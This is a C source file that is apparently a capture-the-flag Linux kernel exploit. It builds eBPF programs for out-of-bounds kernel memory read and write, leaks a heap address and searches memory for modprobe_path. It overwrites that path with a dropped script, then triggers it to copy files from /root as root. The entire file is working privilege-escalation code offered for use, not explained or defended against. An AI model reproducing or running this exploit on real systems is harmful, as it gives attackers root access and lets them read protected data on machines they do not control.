#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/syscall.h>
#include <linux/bpf.h>

#define I(c,d,s,o,i) ((struct bpf_insn){.code=c,.dst_reg=d,.src_reg=s,.off=o,.imm=i})

int mfd;

int bpf_(int c, union bpf_attr *a, int s) { return syscall(__NR_bpf, c, a, s); }

int map_c() {
    union bpf_attr a = {.map_type = 2, .key_size = 4, .value_size = 0x100, .max_entries = 1};
    return bpf_(0, &a, sizeof(a));
}

int map_u(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(2, &a, sizeof(a));
}

int map_l(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(1, &a, sizeof(a));
}

int prog_l(struct bpf_insn *p, int n) {
    union bpf_attr a = {.prog_type = 1, .insns = (uint64_t)p, .insn_cnt = n, .license = (uint64_t)"GPL"};
    return bpf_(5, &a, sizeof(a));
}

int prog_r(int f) {
    char d[64] = {0};
    union bpf_attr a = {.test.prog_fd = f, .test.data_in = (uint64_t)d, .test.data_size_in = 64, .test.repeat = 1};
    return bpf_(10, &a, sizeof(a));
}

int oob_read_prog(int64_t off) {
    int n = 0;
    struct bpf_insn p[64];
    p[n++] = I(0x62, 10, 0, -4, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j1 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0xbf, 6, 0, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x57, 7, 0, 0, 0x3F);
    p[n++] = I(0xb7, 8, 0, 0, 1);
    p[n++] = I(0x6f, 8, 7, 0, 0);
    p[n++] = I(0xb7, 9, 0, 0, 63);
    p[n++] = I(0xcf, 8, 9, 0, 0);
    p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF));
    p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 2, 0, 0, 32);
    p[n++] = I(0x4f, 1, 2, 0, 0);
    p[n++] = I(0x5f, 8, 1, 0, 0);
    p[n++] = I(0x0f, 6, 8, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j2 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0x7b, 0, 7, 8, 0);
    int end = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);
    p[j1].off = end - j1 - 1;
    p[j2].off = end - j2 - 1;
    return prog_l(p, n);
}

int oob_write_prog(int64_t off, uint64_t val) {
    int n = 0;
    struct bpf_insn p[64];
    p[n++] = I(0x62, 10, 0, -4, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j1 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0xbf, 6, 0, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x57, 7, 0, 0, 0x3F);
    p[n++] = I(0xb7, 8, 0, 0, 1);
    p[n++] = I(0x6f, 8, 7, 0, 0);
    p[n++] = I(0xb7, 9, 0, 0, 63);
    p[n++] = I(0xcf, 8, 9, 0, 0);
    p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF));
    p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 2, 0, 0, 32);
    p[n++] = I(0x4f, 1, 2, 0, 0);
    p[n++] = I(0x5f, 8, 1, 0, 0);
    p[n++] = I(0x0f, 6, 8, 0, 0);
    p[n++] = I(0xb7, 3, 0, 0, (int32_t)(val & 0xFFFFFFFF));
    p[n++] = I(0xb7, 4, 0, 0, (int32_t)((val >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 4, 0, 0, 32);
    p[n++] = I(0x4f, 3, 4, 0, 0);
    p[n++] = I(0x7b, 6, 3, 0, 0);
    int end = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);
    p[j1].off = end - j1 - 1;
    return prog_l(p, n);
}

uint64_t arb_read(int64_t off) {
    uint32_t k = 0; uint64_t v[32] = {0}; v[0] = 63;
    map_u(&k, v);
    int fd = oob_read_prog(off);
    if (fd < 0) return 0;
    prog_r(fd); close(fd);
    map_l(&k, v);
    return v[1];
}

void arb_write(int64_t off, uint64_t val) {
    uint32_t k = 0; uint64_t v[32] = {0}; v[0] = 63;
    map_u(&k, v);
    int fd = oob_write_prog(off, val);
    if (fd < 0) return;
    prog_r(fd); close(fd);
}

int main() {
    setbuf(stdout, NULL);
    puts("=== PWN v15 ===");

    mfd = map_c();
    if (mfd < 0) { puts("map fail"); return 1; }

    system("echo '#!/bin/sh' > /tmp/x");
    system("echo 'cat /root/* > /tmp/f' >> /tmp/x");
    system("chmod +x /tmp/x");
    system("echo -ne '\\xff\\xff\\xff\\xff' > /tmp/p");
    system("chmod +x /tmp/p");

    /* Get heap pointer to estimate physical location */
    uint64_t heap = 0;
    for (int64_t off = -0x800; off < 0x200; off += 8) {
        uint64_t v = arb_read(off);
        if (v && (v >> 48) == 0xffff && (v >> 32) != 0xffffffff) {
            heap = v;
            break;
        }
    }
    if (!heap) { puts("no heap"); return 1; }
    printf("h=%lx\n", heap);

    /* Extract physical address from heap VA (mask off physmap base) */
    /* Physmap base is typically 0xffff888000000000 or shifted by KASLR */
    /* The lower ~36-40 bits are the physical address */
    uint64_t heap_phys = heap & 0xFFFFFFFFFFULL;  /* Lower 40 bits */
    printf("heap_phys~=%lx (%ldMB)\n", heap_phys, heap_phys/0x100000);

    /* modprobe_path is at vmlinux offset 0x12be1e0 */
    /* Kernel typically loaded at physical 0x1000000 (16MB) */
    /* So modprobe_path physical = 0x1000000 + 0x12be1e0 = 0x22be1e0 (~35MB) */

    /* Calculate expected offset from heap to modprobe */
    int64_t expected_off = 0x22be1e0 - heap_phys;
    printf("expected_off=%ld (0x%lx)\n", expected_off, (uint64_t)expected_off);

    /* Search strategy:
     * 1. First do a coarse search every 0x10000 (64KB) around expected offset
     * 2. When we find a page with "/sbi" pattern, do fine search
     */

    puts("Phase 1: Coarse scan for /sbin...");
    int64_t found_page = -1;

    /* Search ±16MB around expected offset, every 64KB */
    int64_t search_start = expected_off - 0x1000000;  /* -16MB from expected */
    int64_t search_end = expected_off + 0x1000000;    /* +16MB from expected */

    for (int64_t page_off = search_start; page_off < search_end; page_off += 0x10000) {
        /* Sample at within-page offset 0x1e0 (modprobe_path file offset & 0xfff) */
        int64_t off = page_off + 0x1e0;
        uint64_t v = arb_read(off);

        /* Check for "/sbin" or "/tmp/" patterns */
        if ((v & 0xFFFFFFFFFFULL) == 0x6e6962732fULL ||  /* /sbin */
            (v & 0xFFFFFFULL) == 0x706d742fULL) {       /* /tmp/ (less significant, already changed?) */
            printf("Candidate @%ld (0x%lx): %lx\n", off, (uint64_t)off, v);
            found_page = page_off;
            break;
        }

        /* Also try offset 0 in case modprobe_path is page-aligned differently */
        v = arb_read(page_off);
        if ((v & 0xFFFFFFFFFFULL) == 0x6e6962732fULL) {
            printf("Candidate @%ld (0x%lx): %lx\n", page_off, (uint64_t)page_off, v);
            found_page = page_off;
            break;
        }

        if ((page_off - search_start) % 0x400000 == 0) {
            printf("@%+ldMB (off=%ld)\n", (page_off - expected_off)/0x100000, page_off);
        }
    }

    if (found_page >= 0) {
        puts("Phase 2: Fine search in found page...");
        /* Search the found 64KB region at 8-byte granularity */
        for (int64_t off = found_page; off < found_page + 0x10000; off += 8) {
            uint64_t v = arb_read(off);
            if ((v & 0xFFFFFFFFFFULL) == 0x6e6962732fULL) {
                printf("Found /sbin @%ld = %lx\n", off, v);
                char *c = (char*)&v;
                if (c[5]=='/' && c[6]=='m') {
                    printf("HIT - modprobe! Overwriting...\n");
                    /* Overwrite with "/tmp/x\0\0" = 0x0000782f706d742f */
                    arb_write(off, 0x782f706d742fULL);
                    uint64_t check = arb_read(off);
                    printf("Verify: %lx\n", check);

                    puts("Triggering...");
                    system("/tmp/p 2>/dev/null");
                    sleep(1);

                    puts("=== FLAG ===");
                    system("cat /tmp/f");
                    system("cat /root/*");
                    return 0;
                }
            }
        }
    }

    /* If coarse search failed, try the exact calculated offset */
    puts("Trying exact calculated offset...");
    uint64_t v = arb_read(expected_off);
    printf("@expected %ld: %lx\n", expected_off, v);

    /* Try with page offset 0x1e0 */
    int64_t page_aligned_off = (expected_off & ~0xFFFLL) + 0x1e0;
    v = arb_read(page_aligned_off);
    printf("@page_aligned %ld: %lx\n", page_aligned_off, v);

    /* Alternative: search backward from heap (kernel is usually at lower addresses) */
    puts("Alternative: backward search...");
    for (int64_t off = -0x100000; off >= -0x8000000; off -= 0x10000) {
        uint64_t v = arb_read(off + 0x1e0);
        if ((v & 0xFFFFFFFFFFULL) == 0x6e6962732fULL) {
            printf("Found /sbin @%ld = %lx\n", off + 0x1e0, v);
            char *c = (char*)&v;
            if (c[5]=='/' && c[6]=='m') {
                printf("HIT!\n");
                arb_write(off + 0x1e0, 0x782f706d742fULL);
                system("/tmp/p 2>/dev/null");
                sleep(1);
                system("cat /tmp/f");
                system("cat /root/*");
                return 0;
            }
        }
        v = arb_read(off);
        if ((v & 0xFFFFFFFFFFULL) == 0x6e6962732fULL) {
            printf("Found /sbin @%ld = %lx\n", off, v);
            char *c = (char*)&v;
            if (c[5]=='/' && c[6]=='m') {
                printf("HIT!\n");
                arb_write(off, 0x782f706d742fULL);
                system("/tmp/p 2>/dev/null");
                sleep(1);
                system("cat /tmp/f");
                system("cat /root/*");
                return 0;
            }
        }
        if ((-off) % 0x1000000 == 0) printf("@-%ldMB\n", (-off)/0x100000);
    }

    puts("Not found");
    system("cat /tmp/f 2>/dev/null");
    return 0;
}
